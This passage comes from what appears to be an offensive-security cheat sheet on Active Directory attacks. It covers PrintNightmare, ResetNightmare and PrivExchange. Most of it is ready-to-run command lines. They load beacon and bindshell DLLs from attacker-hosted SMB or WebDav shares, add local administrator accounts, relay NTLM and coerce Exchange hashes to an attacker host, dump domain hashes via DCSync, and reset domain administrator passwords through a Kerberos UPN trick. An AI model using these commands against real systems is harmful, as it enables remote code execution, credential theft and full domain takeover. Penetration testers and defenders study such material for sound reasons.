  Import-Module .\Invoke-BuildAnonymousSMBServer.ps1; Invoke-BuildAnonymousSMBServer -Path C:\Share -Mode Enable
  ```

* Using WebDav with [SharpWebServer](https://github.com/mgeeky/SharpWebServer) (Doesn't require admin rights):

  ```ps1
  SharpWebServer.exe port=8888 dir=c:\users\public verbose=true
  ```

When using WebDav instead of SMB, you must add `@[PORT]` to the hostname in the URI, e.g.: `\\172.16.1.5@8888\Downloads\beacon.dll`
WebDav client **must** be activated on exploited target. By default it is not activated on Windows workstations (you have to `net start webclient`) and it's not installed on servers. Here is how to detect activated webdav:

```ps1
nxc smb -u user -p password -d domain.local -M webdav [TARGET]
```

**Trigger the exploit**:

* [cube0x0/SharpNightmare](https://github.com/cube0x0/CVE-2021-1675)

  ```powershell
  # require a modified Impacket: https://github.com/cube0x0/impacket
  python3 ./CVE-2021-1675.py hackit.local/domain_user:Pass123@192.168.1.10 '\\192.168.1.215\smb\addCube.dll'
  python3 ./CVE-2021-1675.py hackit.local/domain_user:Pass123@192.168.1.10 'C:\addCube.dll'
  ## LPE
  SharpPrintNightmare.exe C:\addCube.dll
  ## RCE using existing context
  SharpPrintNightmare.exe '\\192.168.1.215\smb\addCube.dll' 'C:\Windows\System32\DriverStore\FileRepository\ntprint.inf_amd64_addb31f9bff9e936\Amd64\UNIDRV.DLL' '\\192.168.1.20'
  ## RCE using runas /netonly
  SharpPrintNightmare.exe '\\192.168.1.215\smb\addCube.dll'  'C:\Windows\System32\DriverStore\FileRepository\ntprint.inf_amd64_83aa9aebf5dffc96\Amd64\UNIDRV.DLL' '\\192.168.1.10' hackit.local domain_user Pass123
  ```

* [calebstewart/Invoke-Nightmare](https://github.com/calebstewart/CVE-2021-1675)

  ```powershell
  ## LPE only (PS1 + DLL)
  Import-Module .\cve-2021-1675.ps1
  Invoke-Nightmare # add user `adm1n`/`P@ssw0rd` in the local admin group by default
  Invoke-Nightmare -DriverName "Dementor" -NewUser "d3m3nt0r" -NewPassword "AzkabanUnleashed123*" 
  Invoke-Nightmare -DLL "C:\absolute\path\to\your\bindshell.dll"
  ```

* [gentilkiwi/mimikatz v2.2.0-20210709+](https://github.com/gentilkiwi/mimikatz/releases)

  ```powershell
  ## LPE
  misc::printnightmare /server:DC01 /library:C:\Users\user1\Documents\mimispool.dll
  ## RCE
  misc::printnightmare /server:CASTLE /library:\\10.0.2.12\smb\beacon.dll /authdomain:LAB /authuser:Username /authpassword:Password01 /try:50
  ```

* [outflanknl/PrintNightmare](https://github.com/outflanknl/PrintNightmare)

  ```powershell
  PrintNightmare [target ip or hostname] [UNC path to payload Dll] [optional domain] [optional username] [optional password]
  ```

**Debug informations**

| Error  | Message               | Debug                                    |
|--------|-----------------------|------------------------------------------|
| 0x5    | `rpc_s_access_denied` | Permissions on the file in the SMB share |
| 0x525  | `ERROR_NO_SUCH_USER`  | The specified account does not exist.    |
| 0x180  | unknown error code    | Share is not SMB2                        |

## References

* [Playing with PrintNightmare - 0xdf - Jul 8, 2021](https://0xdf.gitlab.io/2021/07/08/playing-with-printnightmare.html)
* [A Practical Guide to PrintNightmare in 2024 - itm4n - Jan 28, 2024](https://itm4n.github.io/printnightmare-exploitation/)

---

## ResetNightmare

> CVE-2026-27912

* [Semperis-Community/ResetNightmare](https://github.com/Semperis-Community/ResetNightmare) - POC tool for ResetNightmare (CVE-2026-27912)

    ```ps1
    . .\ResetNightmare.ps1

    Invoke-ResetNightmare `
        -TargetAccount "victim" `
        -TargetNewPassword "NewP@ssw0rd!" `
        -UPNUser "controlledUser" `
        -UPNUserPassword "ControlledP@ss!"
    ```

* [Pennyw0rth/NetExec](https://github.com/Pennyw0rth/NetExec) - resetnightmare module

    ```ps1
    nxc ldap 10.10.10.10 -u user -p password -M resetnightmare -o TARGET='administrator' NEW_PASSWORD='P@ssw0rd' UPN_USER='nxc$' UPN_PASSWORD='Password123!'
    ```

**Exploitation**:

1. An attacker has obtained a user named **UPNUser**, with no special permissions other than the ability to modify their own UPN value.
2. The attacker sets the user's UPN to the `SamAccountName` of the targeted account; for example, **DemoAdmin1**. This action does not require bypassing UPN uniqueness verification checks. **DemoAdmin1**'s actual UPN should be **<DemoAdmin1@demo.lab>**, so setting **UPNUser**'s UPN to just **DemoAdmin1** is allowed.

    ```ps1
    bloodyAD -H 10.10.10.10 -d domain.lab -u Attacker -p 'Password123!' get object 'DemoAdmin1' --attr sAMAccountName
    bloodyAD -H 10.10.10.10 -d domain.lab -u Attacker -p 'Password123!' set object UPNUser userPrincipalName -v DemoAdmin1
    ```

3. The attacker requests a TGT for `kadmin/changepw` by specifying **DemoAdmin1** as the user name, `NT-ENTERPRISE` as the name type, and **UPNUser**'s password.

    ```ps1
    badTGT 'kerberos+pw://domain.lab\DemoAdmin1:Password123!@10.10.10.10/?ptype=10' --ccache UPNUser.ccache --sname kadmin/changepw
    ```

4. The DC returns a `TGT_REP` with a TGT for **UPNUser** (as indicated by `PAC_REQUESTOR_SID` in the PAC), but with the username **DemoAdmin1**(NT_ENTERPRISE).

5. Using this ticket to issue a password change request will reset **UPNUser**'s password. To escalate privileges, the attacker changes or clears **UPNUser**'s UPN value, leaving no user with the UPN appearing on the ticket.

    ```ps1
    bloodyAD -H 10.10.10.10 -d domain.lab -u Attacker -p 'Password123!' set object UPNUser userPrincipalName -v UPNUser
    badchangepw 'kerberos+ccache://domain.lab\DemoAdmin1:UPNUser.ccache@10.10.10.10' 'newAdminPwd1!'
    ```

6. Trying to use this ticket for a `TGS_REQ` after the UPN change will result in a `KDC_ERR_TGT_REVOKED` error, due to the `PAC_REQUESTOR_SID` patch, blocking impersonation. However, by using this ticket to construct the password change request, the password change works.

7. Now, the attacker can request a new TGT for **DemoAdmin1**, without specifying the `NT-ENTERPRISE` name type. The request now works and the name type of the ticket is `NT-PRINCIPAL`, indicating that the ticket belongs to the real (SamAccountName) **DemoAdmin1** user.

## References

* [Exploiting AD ResetNightmare (CVE-2026-27912) and KerberLoss (CVE-2026-25177) from Linux - Baptiste Crépin - August 10, 2026](https://cravaterouge.com/articles/resetnightmare/)
* [Identity Crisis: Novel Vulnerabilities Leading to Kerberos Downgrade, DoS, and Full Domain Takeover - Shai Laron - August 05, 2026](https://www.semperis.com/blog/identity-crisis-novel-vulnerabilities-leading-to-kerberos-downgrade-dos-and-full-domain-takeover/)

---

## PrivExchange

Exchange your privileges for Domain Admin privs by abusing Exchange.
:warning: You need a shell on a user account with a mailbox.

1. Exchange server hostname or IP address

    ```bash
    pth-net rpc group members "Exchange Servers" -I dc01.domain.local -U domain/username
    ```

2. Relay of the Exchange server authentication and privilege escalation (using ntlmrelayx from Impacket).

    ```powershell
    ntlmrelayx.py -t ldap://dc01.domain.local --escalate-user username
    ```

3. Subscription to the push notification feature (using privexchange.py or powerPriv), uses the credentials of the current user to authenticate to the Exchange server. Forcing the Exchange server's to send back its NTLMv2 hash to a controlled machine.

    ```bash
    # https://github.com/dirkjanm/PrivExchange/blob/master/privexchange.py
    python privexchange.py -ah xxxxxxx -u xxxx -d xxxxx
    python privexchange.py -ah 10.0.0.2 mail01.domain.local -d domain.local -u user_exchange -p pass_exchange
    
    # https://github.com/G0ldenGunSec/PowerPriv 
    powerPriv -targetHost corpExch01 -attackerHost 192.168.1.17 -Version 2016
    ```

4. Profit using secretdumps from Impacket, the user can now perform a dcsync and get another user's NTLM hash

    ```bash
    python secretsdump.py xxxxxxxxxx -just-dc
    python secretsdump.py lab/buff@192.168.0.2 -ntds ntds -history -just-dc-ntlm
    ```

5. Clean your mess and restore a previous state of the user's ACL

    ```powershell
    python aclpwn.py --restore ../aclpwn-20190319-125741.restore
    ```

Alternatively you can use the Metasploit module

[`use auxiliary/scanner/http/exchange_web_server_pushsubscription`](https://github.com/rapid7/metasploit-framework/pull/11420)

Alternatively you can use an all-in-one tool : Exchange2domain.

```powershell
git clone github.com/Ridter/Exchange2domain 
python Exchange2domain.py -ah attackterip -ap listenport -u user -p password -d domain.com -th DCip MailServerip
python Exchange2domain.py -ah attackterip -u user -p password -d domain.com -th DCip --just-dc-user krbtgt MailServerip
```

## References

* [Abusing Exchange: One API call away from Domain Admin - Dirk-jan Mollema](https://dirkjanm.io/abusing-exchange-one-api-call-away-from-domain-admin)
* [Exploiting PrivExchange - April 11, 2019 - @chryzsh](https://chryzsh.github.io/exploiting-privexchange/)
* [[PrivExchange] From user to domain admin in less than 60sec ! - davy](http://blog.randorisec.fr/privexchange-from-user-to-domain-admin-in-less-than-60sec/)
* [Red Teaming Made Easy with Exchange Privilege Escalation and PowerPriv - Thursday, January 31, 2019 - Dave](http://blog.redxorblue.com/2019/01/red-teaming-made-easy-with-exchange.html)

---

**[`^        back to top        ^`](#overview)** · **[← Back to Articles Catalog](../README.md)**
